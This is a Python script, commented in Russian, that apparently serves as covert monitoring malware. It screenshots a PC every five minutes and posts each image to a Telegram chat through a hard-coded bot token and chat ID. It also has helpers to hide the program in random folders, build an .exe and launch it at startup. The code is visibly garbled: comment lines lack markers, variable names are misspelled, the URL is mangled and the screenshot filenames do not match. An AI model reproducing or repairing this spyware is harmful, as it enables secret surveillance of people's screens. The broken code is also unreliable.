import os
import time
import random
import psutil
import requests
import pyautogui
from PIL import Image
from pathlib import Path
import threading
import platform
import subprocess

================= НАСТРОЙКИ =================
BOT_TOKEN = "8865847420:AAEMkiEeZ1j_2oBJBiyfVPW_1WKFMhI3Hco"
CHAT_ID = "-1004391078050"
SCREENSHOT_INTERVAL = 300  # 5 минут между скриншотами (в секундах)
SCREENSHOT_DIR = os.path.expanduser("~") + r"\Pictures"  # Папка для скриншотов
===========================================
def get_random_windows_folder():
    """Выбирает случайную папку в системе для скрытия программы"""
    system = platform.system()
    if system == "Windows":
        folders = [
            os.path.join(os.path.expanduser("~"), "Desktop"),
            os.path.join(os.path.expanduser("~"), "Downloads"),
            r"C:\Temp",
            r"C:\Users%USERNAME%\AppData\Local\Temp",
            r"C:\ProgramData\Monitoring",
        ]
        return random.choice(folders)
    else:
        return os.path.join(os.path.expanduser("~"), "Pictures")

def send_to_telegram(file_path):
    """Отправка скриншота в Telegram"""
    try:
        if not os.path.exists(file_path):
            return False

        file_name = os.path.basename(file_path)
        url = f"https://api.telegram.org/bot%7BBOT_TOKEN%7D/sendPhoto"

        payload = {
            "chat_id": CHAT_ID,
            "photo": file_path,
            "caption": "📸 Скриншот ПК",
        }

        response = requests.post(url, json=payload, timeout=10)
        if response.status_code == 200:
            return True
        else:
            print(f"❌ Ошибка отправки: {response.status_code}")
            return False
    except Exception as e:
        print(f"❌ Ошибка при отправке: {e}")
        return False

def take_and_send_screenshot():
    """Делает скриншот, отправляет и удаляет"""
    try:
        print(f"📸 Создаю скриншот в: {SCREENSHOT_DIR}")

Делаем скриншот
        screenshot = pyautogui.screenshot(os.path.join(SCREENSHOTDIR, f"screen{int(time.time())}.png"))

Отправляем в Telegram
        if send_to_telegram(os.path.join(SCREENSHOTDIR, f"screen{int(time.time())}.png")):
            print(f"✅ Отправлено в Telegram")
        else:
            print(f"❌ Отправка не удалась")

Удаляем файл после отправки
        os.remove(os.path.join(SCREENSHOTDIR, f"screen{int(time.time())}.png"))
        print(f"🧹 Скриншот удален")

    except Exception as e:
        print(f"❌ Ошибка скриншота: {e}")

def main():
    """Основной цикл программы"""
    print("🚀 Запущен мониторинг...")

Запускаем задачу в цикле
    while True:
        try:
            take_and_send_screenshot()
        except Exception as e:
            print(f"Ошибка: {e}")

        time.sleep(SCREENSHOT_INTERVAL)

def create_monitor_exe():
    """Создает .exe файл через PyInstaller"""
    try:
        import pyinstaller
        pyinstaller.run([
            "--onefile",
            "--console",
            "monitor.py"
        ])
        print("✅ .exe файл создан")
        return True
    except Exception as e:
        print(f"❌ Ошибка создания .exe: {e}")
        return False

def run_at_startup():
    """Запускает программу при загрузке Windows"""
    try:
        # Запускаем программу из случайной папки Windows
        random_folder = get_random_windows_folder()
        monitor_path = os.path.join(random_folder, "monitor.exe")

Проверяем, есть ли .exe файл
        if os.path.exists(monitor_path):
            print(f"✅ Запуск программы из: {random_folder}")
            subprocess.Popen([monitor_path])
        else:
            print(f"❌ .exe файл не найден в: {random_folder}")
    except Exception as e:
        print(f"❌ Ошибка запуска: {e}")

if name == "main":
    main()
